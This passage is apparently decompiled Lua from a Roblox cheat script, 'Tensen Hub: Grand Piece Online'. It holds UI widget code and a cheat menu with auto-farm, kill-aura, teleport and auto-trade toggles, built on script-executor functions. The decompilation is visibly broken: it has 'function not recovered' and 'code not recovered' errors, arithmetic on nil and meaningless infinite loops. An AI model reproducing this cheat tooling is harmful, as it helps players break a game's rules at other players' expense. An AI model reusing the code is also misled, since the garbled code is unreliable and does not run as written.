					check.Visible = selected[o] == true
					updateSummary()
					fire(opts.Callback, selectedList())
				end)
				table.insert(ob, ob2)
			end
		end
		if sb then
			sb:GetPropertyChangedSignal("Text"):Connect(function()
				fq = sb.Text
				rebuild()
				if open then
					tween(list, { Size = UDim2.new(0, 160, 0, calcH()) })
				end
			end)
		end
		rebuild()
		updateSummary()
		local function setOpen(o)
			if open == o then
				return
			end
			if o then
				open = true
				cg = cg + 1
				repo()
				list.Visible = true
				tween(list, { Size = UDim2.new(0, 160, 0, calcH()) })
				table.insert(
					oc,
					btn:GetPropertyChangedSignal("AbsolutePosition"):Connect(function()
						runCloseDD(btn, closeDD, repo, sp)
					end)
				)
				table.insert(
					oc,
					sp:GetPropertyChangedSignal("Visible"):Connect(function()
						if not sp.Visible then
							closeDD()
						end
					end)
				)
				table.insert(
					oc,
					tp:GetPropertyChangedSignal("Visible"):Connect(function()
						if not tp.Visible then
							closeDD()
						end
					end)
				)
				table.insert(
					oc,
					UserInputService.InputBegan:Connect(function(input)
						local exitBranch = runIsInside(btn, closeDD, input, list)
						if exitBranch == 3 then
							return
						end
					end)
				)
			else
				closeDD()
			end
		end
		btn.MouseButton1Click:Connect(function()
			setOpen(not open)
		end)
		btn.MouseEnter:Connect(function()
			tween(btn, { BackgroundColor3 = C.ElementHover })
		end)
		btn.MouseLeave:Connect(function()
			tween(btn, { BackgroundColor3 = C.Element })
		end)
		return registerFlag(opts.Flag, "multidropdown", {
			Set = function(_, sel)
				table.clear(selected)
				if type(sel) == "table" then
					for _, o in ipairs(sel) do
						selected[o] = true
					end
				end
				rebuild()
				updateSummary()
			end,
			Get = function()
				return selectedList()
			end,
			SetOptions = function(_, no)
				co = no or {}
				for o in pairs(selected) do
					local still = false
					for _, n in ipairs(co) do
						if n == o then
							still = true
							break
						end
					end
					if not still then
						selected[o] = nil
					end
				end
				rebuild()
				updateSummary()
				if open then
					tween(list, { Size = UDim2.new(0, 160, 0, calcH()) })
				end
			end,
			Refresh = function()
				rebuild()
				updateSummary()
			end,
		})
	end

	local function colorToHex(c)
		return string.format("#%02X%02X%02X", math.floor(c.R * 255 + 0.5), math.floor(c.G * 255 + 0.5), math.floor(c.B * 255 + 0.5))
	end
	local function hexToColor(hex)
		hex = tostring(hex or ""):gsub("#", "")
		if #hex ~= 6 then
			return nil
		end
		local r = tonumber(hex:sub(1, 2), 16)
		local g = tonumber(hex:sub(3, 4), 16)
		local b = tonumber(hex:sub(5, 6), 16)
		if not (r and g and b) then
			return nil
		end
		return Color3.fromRGB(r, g, b)
	end

	function SubTab:AddSlider(opts)
		opts = opts or {}
		local mn = opts.Min or 0
		local mx = opts.Max or 100
		local sf = opts.Suffix or ""
		local value = math.clamp(opts.Default or mn, mn, mx)
		local row = newRow(self._card, 32)
		make("TextLabel", {
			Text = opts.Name or "Slider",
			Font = Enum.Font.GothamMedium,
			TextSize = 13,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(0, 0),
			Size = UDim2.new(0.6, 0, 0, 14),
			Parent = row,
		})
		local vl = make("TextLabel", {
			Text = tostring(value) .. sf,
			Font = Enum.Font.Gotham,
			TextSize = 11,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Right,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(0, 1),
			Size = UDim2.new(1, 0, 0, 13),
			Parent = row,
		})
		local track = make("Frame", { Position = UDim2.fromOffset(0, 24), Size = UDim2.new(1, 0, 0, 4), BackgroundColor3 = C.TrackBg, Parent = row })
		circle(track)
		local fill = make("Frame", { Size = UDim2.new(0, 0, 1, 0), BackgroundColor3 = C.Accent, Parent = track })
		circle(fill)
		local knob = make(
			"Frame",
			{ Size = UDim2.fromOffset(12, 12), AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0, 0, 0.5, 0), BackgroundColor3 = C.White, ZIndex = 2, Parent = track }
		)
		circle(knob)
		stroke(knob, C.Accent)
		local hit = make("TextButton", { Text = "", BackgroundTransparency = 1, Position = UDim2.new(0, -6, 0, 16), Size = UDim2.new(1, 12, 0, 20), Parent = row })
		local function apply(v, a, fc)
			value = math.clamp(math.floor(v + 0.5), mn, mx)
			local pct = mx > mn and (value - mn) / (mx - mn) or 0
			vl.Text = tostring(value) .. sf
			if a then
				tween(fill, { Size = UDim2.new(pct, 0, 1, 0) })
				tween(knob, { Position = UDim2.new(pct, 0, 0.5, 0) })
			else
				fill.Size = UDim2.new(pct, 0, 1, 0)
				knob.Position = UDim2.new(pct, 0, 0.5, 0)
			end
			if fc then
				fire(opts.Callback, value)
			end
		end
		local function fromX(x)
			return mn + (mx - mn) * math.clamp((x - track.AbsolutePosition.X) / math.max(track.AbsoluteSize.X, 1), 0, 1)
		end
		local dragging = false
		hit.InputBegan:Connect(function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				dragging = true
				apply(fromX(i.Position.X), true, true)
			end
		end)
		trackConn(
			self._window,
			UserInputService.InputChanged:Connect(function(i)
				if dragging and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
					apply(fromX(i.Position.X), true, true)
				end
			end)
		)
		trackConn(
			self._window,
			UserInputService.InputEnded:Connect(function(i)
				if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
					dragging = false
				end
			end)
		)
		apply(value, false, false)
		return registerFlag(opts.Flag, "slider", {
			Set = function(_, v)
				apply(v, true, true)
			end,
			Get = function()
				return value
			end,
		})
	end

	local function hsvToColor(h, s, v)
		return Color3.fromHSV(h, s, v)
	end
	local function colorToHSV(c)
		return c:ToHSV()
	end

	function SubTab:AddColorPicker(opts)
		opts = opts or {}
		local value = (typeof(opts.Default) == "Color3" and opts.Default) or hexToColor(opts.Default) or Color3.fromRGB(255, 255, 255)
		local h, s, v = colorToHSV(value)
		local row = newRow(self._card, 30)
		rowLabels(row, opts.Name or "Color", opts.Description, 44)

		local swatch = make(
			"TextButton",
			{ Text = "", Size = UDim2.fromOffset(34, 18), AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, 0, 0.5, 0), BackgroundColor3 = value, Parent = row }
		)
		corner(swatch, 5)
		stroke(swatch, C.Border)

		local win = self._window
		local sp = self._page
		local tp = self._tab._page
		local panel = make(
			"Frame",
			{ Visible = false, Active = true, Size = UDim2.fromOffset(200, 0), BackgroundColor3 = C.Element, ClipsDescendants = true, ZIndex = 100, Parent = win.ScreenGui }
		)
		corner(panel, 6)
		stroke(panel)
		table.insert(win._noDrag, panel)
		local inner = make("Frame", { Position = UDim2.fromOffset(0, 0), Size = UDim2.fromOffset(200, 168), BackgroundTransparency = 1, ZIndex = 101, Parent = panel })
		pad(inner, 10, 10, 10, 10)

		local svBox = make("Frame", { Position = UDim2.fromOffset(0, 0), Size = UDim2.new(1, 0, 0, 110), BackgroundColor3 = hsvToColor(h, 1, 1), ZIndex = 101, Parent = inner })
		corner(svBox, 4)
		make("UIGradient", { Color = ColorSequence.new(Color3.new(1, 1, 1), hsvToColor(h, 1, 1)), Parent = svBox })
		local svBlack = make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundColor3 = Color3.new(0, 0, 0), ZIndex = 102, Parent = svBox })
		corner(svBlack, 4)
		make("UIGradient", { Rotation = 90, Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 1), NumberSequenceKeypoint.new(1, 0) }), Parent = svBlack })
		local svCursor = make("Frame", { AnchorPoint = Vector2.new(0.5, 0.5), Size = UDim2.fromOffset(8, 8), BackgroundColor3 = Color3.new(1, 1, 1), ZIndex = 103, Parent = svBox })
		circle(svCursor)
		stroke(svCursor, Color3.new(0, 0, 0))
		local svHit = make("TextButton", { Text = "", BackgroundTransparency = 1, Size = UDim2.fromScale(1, 1), ZIndex = 104, Parent = svBox })

		local hueBox = make("Frame", { Position = UDim2.fromOffset(0, 118), Size = UDim2.new(1, 0, 0, 12), BackgroundColor3 = Color3.new(1, 1, 1), ZIndex = 101, Parent = inner })
		corner(hueBox, 4)
		make("UIGradient", {
			Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0.00, Color3.fromRGB(255, 0, 0)),
				ColorSequenceKeypoint.new(0.17, Color3.fromRGB(255, 255, 0)),
				ColorSequenceKeypoint.new(0.33, Color3.fromRGB(0, 255, 0)),
				ColorSequenceKeypoint.new(0.50, Color3.fromRGB(0, 255, 255)),
				ColorSequenceKeypoint.new(0.67, Color3.fromRGB(0, 0, 255)),
				ColorSequenceKeypoint.new(0.83, Color3.fromRGB(255, 0, 255)),
				ColorSequenceKeypoint.new(1.00, Color3.fromRGB(255, 0, 0)),
			}),
			Parent = hueBox,
		})
		local hueCursor = make(
			"Frame",
			{
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.new(0, 0, 0.5, 0),
				Size = UDim2.fromOffset(4, 16),
				BackgroundColor3 = Color3.new(1, 1, 1),
				ZIndex = 103,
				Parent = hueBox,
			}
		)
		corner(hueCursor, 2)
		stroke(hueCursor, Color3.new(0, 0, 0))
		local hueHit =
			make("TextButton", { Text = "", BackgroundTransparency = 1, Position = UDim2.fromOffset(0, -4), Size = UDim2.new(1, 0, 0, 20), ZIndex = 104, Parent = hueBox })

		local hexHolder = make("Frame", { Position = UDim2.fromOffset(0, 140), Size = UDim2.new(1, 0, 0, 22), BackgroundColor3 = C.WindowBg, ZIndex = 101, Parent = inner })
		corner(hexHolder, 5)
		local hexBox = make("TextBox", {
			Text = colorToHex(value),
			PlaceholderText = "#FFFFFF",
			PlaceholderColor3 = C.Placeholder,
			Font = Enum.Font.Gotham,
			TextSize = 11,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Center,
			BackgroundTransparency = 1,
			ClearTextOnFocus = false,
			Size = UDim2.fromScale(1, 1),
			ZIndex = 102,
			Parent = hexHolder,
		})

		local function applyVisuals(a)
			local hueColor = hsvToColor(h, 1, 1)
			if a then
				tween(swatch, { BackgroundColor3 = value })
			else
				swatch.BackgroundColor3 = value
			end
			svBox.BackgroundColor3 = hueColor
			for _, g in ipairs(svBox:GetChildren()) do
				if g:IsA("UIGradient") and g.Parent == svBox then
					g.Color = ColorSequence.new(Color3.new(1, 1, 1), hueColor)
				end
			end
			svCursor.Position = UDim2.new(s, 0, 1 - v, 0)
			svCursor.BackgroundColor3 = v > 0.5 and Color3.new(0, 0, 0) or Color3.new(1, 1, 1)
			hueCursor.Position = UDim2.new(h, 0, 0.5, 0)
			hexBox.Text = colorToHex(value)
		end
		local function recompute(fc, a)
			value = hsvToColor(h, s, v)
			applyVisuals(a)
			if fc then
				fire(opts.Callback, value)
			end
		end

		local svDragging = false
		local hueDragging = false
		local function svFrom(px, py)
			local p, sz = svBox.AbsolutePosition, svBox.AbsoluteSize
			s = math.clamp((px - p.X) / math.max(sz.X, 1), 0, 1)
			v = 1 - math.clamp((py - p.Y) / math.max(sz.Y, 1), 0, 1)
		end
		local function hueFrom(px)
			local p, sz = hueBox.AbsolutePosition, hueBox.AbsoluteSize
			h = math.clamp((px - p.X) / math.max(sz.X, 1), 0, 1)
		end
		svHit.InputBegan:Connect(function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				svDragging = true
				svFrom(i.Position.X, i.Position.Y)
				recompute(true, false)
			end
		end)
		hueHit.InputBegan:Connect(function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				hueDragging = true
				hueFrom(i.Position.X)
				recompute(true, false)
			end
		end)
		local moveConn = UserInputService.InputChanged:Connect(function(i)
			if i.UserInputType ~= Enum.UserInputType.MouseMovement and i.UserInputType ~= Enum.UserInputType.Touch then
				return
			end
			if svDragging then
				svFrom(i.Position.X, i.Position.Y)
				recompute(true, false)
			elseif hueDragging then
				hueFrom(i.Position.X)
				recompute(true, false)
			end
		end)
		local endConn = UserInputService.InputEnded:Connect(function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				svDragging = false
				hueDragging = false
			end
		end)
		hexBox.FocusLost:Connect(function()
			local c = hexToColor(hexBox.Text)
			if c then
				value = c
				h, s, v = colorToHSV(c)
				recompute(true, true)
			else
				hexBox.Text = colorToHex(value)
			end
		end)

		local open = false
		local cg = 0
		local oc = {}
		local function repo()
			local inset = GuiService:GetGuiInset()
			local p, sz = swatch.AbsolutePosition, swatch.AbsoluteSize
			panel.Position = UDim2.fromOffset(p.X + inset.X + sz.X - 200, p.Y + inset.Y + sz.Y + 4)
		end
		local function closePanel()
			if not open then
				return
			end
			open = false
			cg = cg + 1
			for _, c in ipairs(oc) do
				c:Disconnect()
			end
			table.clear(oc)
			tween(panel, { Size = UDim2.fromOffset(200, 0) })
			local g = cg
			task.delay(0.16, function()
				if g == cg and not open then
					panel.Visible = false
				end
			end)
		end
		local function setOpen(o)
			if open == o then
				return
			end
			if o then
				open = true
				cg = cg + 1
				repo()
				panel.Visible = true
				tween(panel, { Size = UDim2.fromOffset(200, 168) })
				table.insert(
					oc,
					swatch:GetPropertyChangedSignal("AbsolutePosition"):Connect(function()
						local bp, bs = swatch.AbsolutePosition, swatch.AbsoluteSize
						local pp, ps = sp.AbsolutePosition, sp.AbsoluteSize
						if bp.Y + bs.Y < pp.Y or bp.Y > pp.Y + ps.Y then
							closePanel()
						else
							repo()
						end
					end)
				)
				table.insert(
					oc,
					sp:GetPropertyChangedSignal("Visible"):Connect(function()
						if not sp.Visible then
							closePanel()
						end
					end)
				)
				table.insert(
					oc,
					tp:GetPropertyChangedSignal("Visible"):Connect(function()
						if not tp.Visible then
							closePanel()
						end
					end)
				)
				table.insert(
					oc,
					UserInputService.InputBegan:Connect(function(input)
						if not (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) then
							return
						end
						local pos = Vector2.new(input.Position.X, input.Position.Y)
						if not isInside(swatch, pos) and not isInside(panel, pos) then
							closePanel()
						end
					end)
				)
			else
				closePanel()
			end
		end
		swatch.MouseButton1Click:Connect(function()
			setOpen(not open)
		end)
		swatch.MouseEnter:Connect(function()
			tween(swatch, { BackgroundColor3 = value })
		end)
		recompute(false, false)
		trackConn(self._window, moveConn)
		trackConn(self._window, endConn)
		return registerFlag(opts.Flag, "color", {
			Set = function(_, c)
				c = (typeof(c) == "Color3" and c) or hexToColor(c)
				if not c then
					return
				end
				value = c
				h, s, v = colorToHSV(c)
				recompute(false, true)
			end,
			Get = function()
				return value
			end,
			GetHex = function()
				return colorToHex(value)
			end,
			_connections = { moveConn, endConn },
		})
	end

	return Library
end)()
getgenv().TensenUILib = r27_5
getgenv().__TensenGuiBefore = {}
r6_22 = nil
pcall(function()
	r6_22 = gethui()
end)
if not (r6_22) then
	r6_22 = game:GetService("CoreGui")
end
getgenv().__TensenGuiRoot = r6_22
for _, r43_5 in ipairs(r6_22:GetChildren()) do
	getgenv().__TensenGuiBefore[r43_5] = true
end
r104_4 = r27_5:CreateWindow({
	Name = "Tensen Hub: Grand Piece Online",
	BrandSubtitle = "By ttaapper & yaoei",
	Size = UDim2.fromOffset(720, 500),
	ToggleKey = Enum.KeyCode.F15,
	LoadingAnimation = true,
	LoadingText = "Tensen Hub",
	LoadingSubtitle = "Grand Piece Online",
	LoadingFooter = "By ttaapper & yaoei",
})
getgenv().TensenOwnGuis = {}
r6_23 = getgenv().__TensenGuiRoot
if r6_23 then
	local t11124_6882_1_1, t11124_6882_1_2, t11124_6882_1_3 = (nil )(r6_23:GetChildren())
	for r45_3, r46_3 in nil, t11124_6882_1_2, t11124_6882_1_3 do
		if not ((r46_3:IsA("LayerCollector")) and not (getgenv().__TensenGuiBefore[r46_3])) then
			continue
		end
		table.insert(getgenv().TensenOwnGuis, r46_3)
	end
else
end
do
	getgenv().__TensenGuiBefore = nil
	local notify = r104_4.Notify
	r104_4.Notify = function(s29, s30)
		local s28 = notify(s29, s30)
		pcall(function()
			local t4, t5, t6_1 = ipairs(s29._notificationHolder:GetChildren())
			local t11 = nil
			for _, t6_2 in t4, t5, t6_1 do
				if t6_2.Name == "NotificationSlot" then
					if t11 then
						if t11.LayoutOrder < t6_2.LayoutOrder then
							t11 = t6_2
						end
					else
						t11 = t6_2
					end
				end
			end
			if not (t11) then return end
			local CanvasGroup = t11:FindFirstChildWhichIsA("CanvasGroup")
			if not (CanvasGroup) then return end
			local t17
			if r27_5.Themes then
				t17 = r27_5.Themes[r27_5:GetTheme()] or {}
			else
				t17 = {}
			end
			local uIGradient = CanvasGroup:FindFirstChildOfClass("UIGradient")
			if uIGradient then
				uIGradient:Destroy()
			end
			CanvasGroup.BackgroundColor3 = t17.CardBg or Color3.fromRGB(24, 24, 24)
			CanvasGroup:SetAttribute("Theme_BackgroundColor3", "CardBg")
			for _, t9_1 in ipairs(CanvasGroup:GetChildren()) do
				if t9_1:IsA("TextLabel") then
					t9_1.TextColor3 = t17.White or Color3.new(1, 1, 1)
					t9_1:SetAttribute("Theme_TextColor3", "White")
					if t9_1.Font ~= Enum.Font.GothamBold then
						t9_1.TextTransparency = 0.15
					end
				end
			end
			return
		end)
		return s28
	end
	r4_57 = function(s25, s26, s27)
		if type(s25) == "table" then
			s25 = s25[1]
		end
		local s2 = s25 == nil
		if s27 + 9942309 ~= 475799530 then
			if s2 then
				return s26
			end
		else
			if s2 then
				return s26
			end
		end
		if s25 ~= "" then
			return s25
		end
		return s26
	end
	r20_3 = function(arg1, s7, s8)
		local s17 = {}
		for _, s11_1 in ipairs(s7 or {}) do
			table.insert(s17, s11_1)
		end
		for _, s15_1 in ipairs(r73_2(s8)) do
			if not table.find(s17, s15_1) then
				table.insert(s17, s15_1)
			end
		end
		return s17
	end
	local r28_4 = game.PlaceId == 11424731604
	r29_2 = function(arg1)
		local s2 = { TensenDead = true }
		local s5 = function()
			return s2
		end
		local s7 = setmetatable
		local s8 = {}
		local s14 = function()
			return s5
		end
		s8.__index = s14
		return s7(s2, s8)
	end
	local r3_41 = function(s24, s25)
		if r28_4 then
			return r29_2(s2)
		end
		if r167 then
			return r104_4:AddTab(s24)
		end
	end
	local r105_1 = r104_4:AddTab({ Name = "Player", Icon = "player", Subtitle = "Movement, protection and shop" })
	r106_1 = r105_1:AddSubTab("Movement")
	r107_1 = r105_1:AddSubTab("Protection")
	r108_1 = r105_1:AddSubTab("Shop")
	local r109_1 = r3_41({ Name = "Auto Farm", Icon = "swords", Subtitle = "Farming and bosses" }, 333168790)
	r112_1 = r109_1:AddSubTab("Config")
	r8_21 = r109_1:AddSubTab("Farm")
	r113_1 = r109_1:AddSubTab("Stats")
	local r109_2 = r3_41({ Name = "Auto Fishing", Icon = "target", Subtitle = "Fishing, bait and fruit" }, nil - 3961798506)
	r9_22 = r109_2:AddSubTab("Fishing")
	r10_19 = r109_2:AddSubTab("Sell Fish")
	r11_16 = r109_2:AddSubTab("Craft Bait")
	r12_11 = r109_2:AddSubTab("Store Fruit")
	local r109_3 = r3_41({ Name = "Traveling", Icon = "compass", Subtitle = "Teleport and tween" }, nil + 492962627)
	r114_1 = r109_3:AddSubTab("Teleport")
	r13_12 = r109_3:AddSubTab("Tween")
	r115_1 = r3_41({ Name = "Private Server", Icon = "shield", Subtitle = "Private server" }, 333168790):AddSubTab("Server")
	r14_4 = r3_41({ Name = "Auto Trade", Icon = "refresh", Subtitle = "Alt to main" }, 333168790):AddSubTab("Trade")
	local r116_1 = r104_4:AddTab({ Name = "Misc", Icon = "settings", Subtitle = "Everything else" })
	r117_1 = r116_1:AddSubTab("Settings")
	r118_1 = r116_1:AddSubTab("Visuals")
	r119_1 = r116_1:AddSubTab("Configs")
	r6_24 = getmetatable(r117_1)
	if r6_24 then
		r6_24 = r6_24.__index
	end
	if not ((type(r6_24) ~= "table") or (r6_24.TensenDescPatched)) then
		r6_24.TensenDescPatched = true
		local r7_17 = function(s30, s31, s32, s33)
			local textLabel = Instance.new("TextLabel")
			textLabel.Name = "TensenDesc"
			textLabel.Text = s31
			textLabel.Font = Enum.Font.Gotham
			textLabel.TextSize = 11
			textLabel.TextColor3 = s33 or Color3.fromRGB(140, 140, 150)
			textLabel.TextXAlignment = Enum.TextXAlignment.Left
			textLabel.BackgroundTransparency = 1
			textLabel.Position = UDim2.fromOffset(0, s32)
			textLabel.Size = UDim2.new(1, 0, 0, 12)
			textLabel.Parent = s30
			return textLabel
		end
		local r15_11 = function(s13, s14)
			for _, s4 in ipairs(s13:GetChildren()) do
				if s14[s4] then
					continue
				end
				if s4:IsA("GuiObject") then
					return s4
				end
			end
		end
		local r16_11 = function(s30)
			local s7 = {}
			for _, s3_1 in ipairs(s30:GetChildren()) do
				s7[s3_1] = true
			end
			return s7
		end
		local addSlider = r6_24.AddSlider
		r6_24.AddSlider = function(s13, s14)
			local s8, s4
			if s14 then
				s8 = s14.Description
				s4 = s8 and s13._card and r16_11(s13._card)
			else
				s8 = s14
				s4 = s8
			end
			local s12 = addSlider(s13, s14)
			if s4 then
				local s2 = r15_11(s13._card, s4)
				if s2 then
					pcall(function()
						local t3, t4, t5 = ipairs(s2:GetChildren())
						local t11 = nil
						for _, t5_1 in t3, t4, t5 do
							while true do
								local t6
								if t5_1:IsA("GuiObject") and t5_1.Position.Y.Offset >= 16 then
									t5_1.Position = t5_1.Position + UDim2.fromOffset(0, 14)
									local t40_77_1_1, t40_77_1_2, t40_77_1_3 = v_1()
									if t40_77_1_1 then
										t5_1 = t40_77_1_3
										continue
									end
									s2.Size = s2.Size + UDim2.fromOffset(0, 14)
									r7_17(s2, s8, 16, t11)
									return
								end
								if t5_1:IsA("TextLabel") then
									if t5_1.TextXAlignment ~= Enum.TextXAlignment.Right then
										break
									end
									t11 = t5_1.TextColor3
									local t75_86_1_1, t75_86_1_2, t75_86_1_3 = v_1()
									if t75_86_1_1 then
										t5_1 = t75_86_1_3
										continue
									end
									s2.Size = s2.Size + UDim2.fromOffset(0, 14)
									r7_17(s2, s8, 16, t11)
									return
								end
								break
							end
						end
						s2.Size = s2.Size + UDim2.fromOffset(0, 14)
						r7_17(s2, s8, 16, t11)
					end)
					return s12
				end
			end
			return s12
		end
		local addButton = r6_24.AddButton
		r6_24.AddButton = function(arg1, s15)
			local s13 = addButton(arg1, s15)
			if s15 then
				local description = s15.Description
				if description and s13 then
					pcall(function()
						local t12 = Instance.new("TextLabel")
						t12.Text = s13.Text
						t12.Font = s13.Font
						t12.TextSize = s13.TextSize
						t12.TextColor3 = s13.TextColor3
						t12.BackgroundTransparency = 1
						local t2 = UDim2.fromOffset(0, 5)
						t12.Position = t2
						t12.Size = UDim2.new(1, 0, 0, 14)
						t12.Parent = s13
						local t3 = r7_17(s13, description, 21)
						t3.TextXAlignment = Enum.TextXAlignment.Center
						t3.TextColor3 = s13.TextColor3
						t3.TextTransparency = 0.35
						s13.Text = ""
						while true do
							t2 = not not t2
							while nil == 1e9 do
								upv100.clock = nil
							end
						end
					end)
					return s13
				end
			end
			return s13
		end
		for _, r49_3 in ipairs({ "AddInput", "AddDropdown", "AddMultiDropdown" }) do
			local r2_65 = r6_24[r49_3]
			r6_24[r49_3] = function(arg1, s28)
				local s26 = r2_65(arg1, s28)
				local s1 = s28 and s28.Callback
				if type(s26) == "table" and type(s26.Set) == "function" and s1 then
					local set = s26.Set
					s26.Set = function(t32, t33, ...)
						set(t32, t33, ...)
						local t2, t3 = pcall((error("function not recovered")))
						local t4_1 = pcall
						if t2 then
							t3 = t3 or t33
						else
							t3 = t33
						end
						t4_1(s1, t3)
					end
					return s26
				end
				return s26
			end
		end
	end
	getgenv().TweenSpeedAutoBoss = getgenv().TweenSpeedMaster or 70
	r112_1:AddSection("Every Farm")
	r112_1:AddDropdown({
		Name = "Weapon Type",
		Description = "The weapon every farm and boss fight uses",
		Options = r102_2,
		Default = r4_57(getgenv().WeaponType, "Melee", 206793394),
		Flag = "WeaponTypeDrop",
		Callback = function(s2)
			if not (type(s2) ~= "table") then
				s2 = s2[1]
			end
			if s2 then
				getgenv().WeaponType = s2
				if r71_1 then
					r71_1()
					return
				end
				return
			end
		end,
	})
	r112_1:AddSlider({
		Name = "Hit Delay",
		Description = "Time between m1 swings for every farm",
		Min = 100,
		Max = 1000,
		Suffix = "ms",
		Default = math.floor((getgenv().HitDelay or 0.4) * 1000),
		Flag = "HitDelaySlider",
		Callback = function(hitDelay)
			getgenv().HitDelay = hitDelay / 1000
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r112_1:AddSlider({
		Name = "Tween Speed",
		Description = "How fast every farm moves you around",
		Min = 0,
		Max = 200,
		Default = getgenv().TweenSpeedMaster or 70,
		Flag = "TweenSpeedSlider",
		Callback = function(tweenSpeed)
			getgenv().TweenSpeedMaster = tweenSpeed
			getgenv().TweenSpeedAutoBoss = tweenSpeed
			getgenv().TweenSpeed = tweenSpeed
			getgenv().CampChaseSpeed = tweenSpeed
			getgenv().CakeTweenSpeed = tweenSpeed
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r112_1:AddParagraph({
		Title = "Applies to",
		Text = "Applies to mob and boss farms. Other travel speeds are set separately.",
	})
	r30_3 = {}
	r15_14 = function(s20, s21, s22)
		if type(s20) == "table" and rawget(s20, "TensenDead") then
			return
		end
		r30_3[s21] = s20:AddParagraph({ Title = "Status", Text = "off" })
	end
	r8_21:AddSection("Farm")
	r15_14(r8_21, "Farm", nil + 412583018)
	r8_21:AddToggle({
		Name = "Auto Farm",
		Description = "Quest and kill the mobs for your level",
		Default = getgenv().autofarm or false,
		Flag = "AutoFarmToggle",
		Callback = function(autoFarm)
			getgenv().autofarm = autoFarm
			if not autoFarm and r69_1 and r69_1.Enabled then
				r70_1()
			end
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r15_14(r8_21, "Scroll", 412582889)
	r8_21:AddToggle({
		Name = "Auto Get Scroll",
		Description = "Camp the scroll spot until you get one (Lvl 325+, First Sea)",
		Default = getgenv().AutoWorldScroll or false,
		Flag = "AutoWorldScrollToggle",
		Callback = function(autoWorldScroll)
			getgenv().AutoWorldScroll = autoWorldScroll
			if not autoWorldScroll then
				getgenv().ScrollHold = false
				if r69_1 and r69_1.Enabled and getgenv().GettingScroll then
					r70_1()
				end
			end
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r15_14(r8_21, "Haki", nil - 3882384407)
	if game.PlaceId ~= 7465136166 then
		r6_30 = "Auto Haki (Lvl 80+) and 25k peli"
	else
		r6_30 = "Auto Haki V2 (WIP)"
	end
	r8_21:AddToggle({
		Name = r6_30,
		Description = "Do the Yeti quest to unlock Buso Haki",
		Default = getgenv().haki or false,
		Flag = "AutoHakiToggle",
		Callback = function(autoHaki)
			getgenv().haki = autoHaki
			if not autoHaki and r69_1 and r69_1.Enabled then
				if r166(2216) > 670 then
					r70_1()
				else
					while true do
					end
				end
			end
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r8_21:AddSection("Kill Aura")
	r15_14(r8_21, "KillAura", nil + 412583018)
	r8_21:AddToggle({
		Name = "Kill Aura",
		Description = "M1 the nearest mob in range",
		Default = getgenv().KillAura or false,
		Flag = "KillAuraToggle",
		Callback = function(killAura)
			getgenv().KillAura = killAura
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r8_21:AddSlider({
		Name = "Kill Aura Range",
		Description = "How far away a mob can be to get hit",
		Min = 5,
		Max = 50,
		Suffix = " studs",
		Default = tonumber(getgenv().KillAuraRange) or 15,
		Flag = "KillAuraRangeSlider",
		Callback = function(killAuraRange)
			getgenv().KillAuraRange = killAuraRange
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r8_21:AddSection("NPC")
	r15_14(r8_21, "NPC", 412582889)
	local r124_1 = r8_21:AddDropdown({
		Name = "Select NPC",
		Description = "Choose an NPC to farm",
		Options = r20_3(nil + 403378436, { "None" }, getgenv().SelectedNPC),
		Default = r4_57(getgenv().SelectedNPC, "None", nil - 4088173902),
		Searchable = true,
		Flag = "SelectNPCDropdown",
		Callback = function(s35)
			if type(s35) == "table" then
				s35 = s35[1]
			end
			getgenv().SelectedNPC = s35 or "None"
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r8_21:AddButton({
		Name = "Check Nearby NPCs",
		Description = "Fill the list with the NPCs close to you",
		Callback = function()
			local s3, s5_1, s2_3, s4_2, s9_1, s5_3, s13
			local function setContent()
				s9_1 = #s3
				s13.Content = s2_3("Found %d nearby", s9_1)
				s13.Type = "success"
				s13.Duration = 3
				s4_2(s5_1, s13)
				return
			end
			if getgenv().NearbyNPCNames then
				local s2 = getgenv().NearbyNPCNames() or {}
				local s4_1 = #s2
				if s4_1 ~= 0 then
					s3 = s2
				else
					local s2_4 = { "None" }
					if not r167 then
						return
					end
					s3 = s2_4
				end
				pcall(function()
					r124_1:SetOptions(s3)
				end)
				s5_1 = table.find
				s2_3 = getgenv()
				s4_2 = not s4_1
				if nil ~= 0.1 then
					error("code not recovered")
				end
				if nil ~= "spawn" then
					s9_1 = 0 or #s3
				else
					if not s2_3(s3, s4_2) then
						s5_3 = s3[1]
						getgenv().SelectedNPC = s5_3
					end
					s5_1 = r104_4
					s4_2 = r104_4.Notify
					s13 = { Title = "NPCs" }
					s2_3 = string.format
					if s3[1] ~= "None" then
						return setContent()
					end
					s9_1 = 0
					if not s9_1 then
						return setContent()
					end
				end
				s13.Content = s2_3("Found %d nearby", s9_1)
				s13.Type = "success"
				s13.Duration = 3
				s4_2(s5_1, s13)
				return
			end
			local s2_1 = {}
			local s4 = #s2_1
			if s4 ~= 0 then
				s3 = s2_1
			else
				local s2_2 = { "None" }
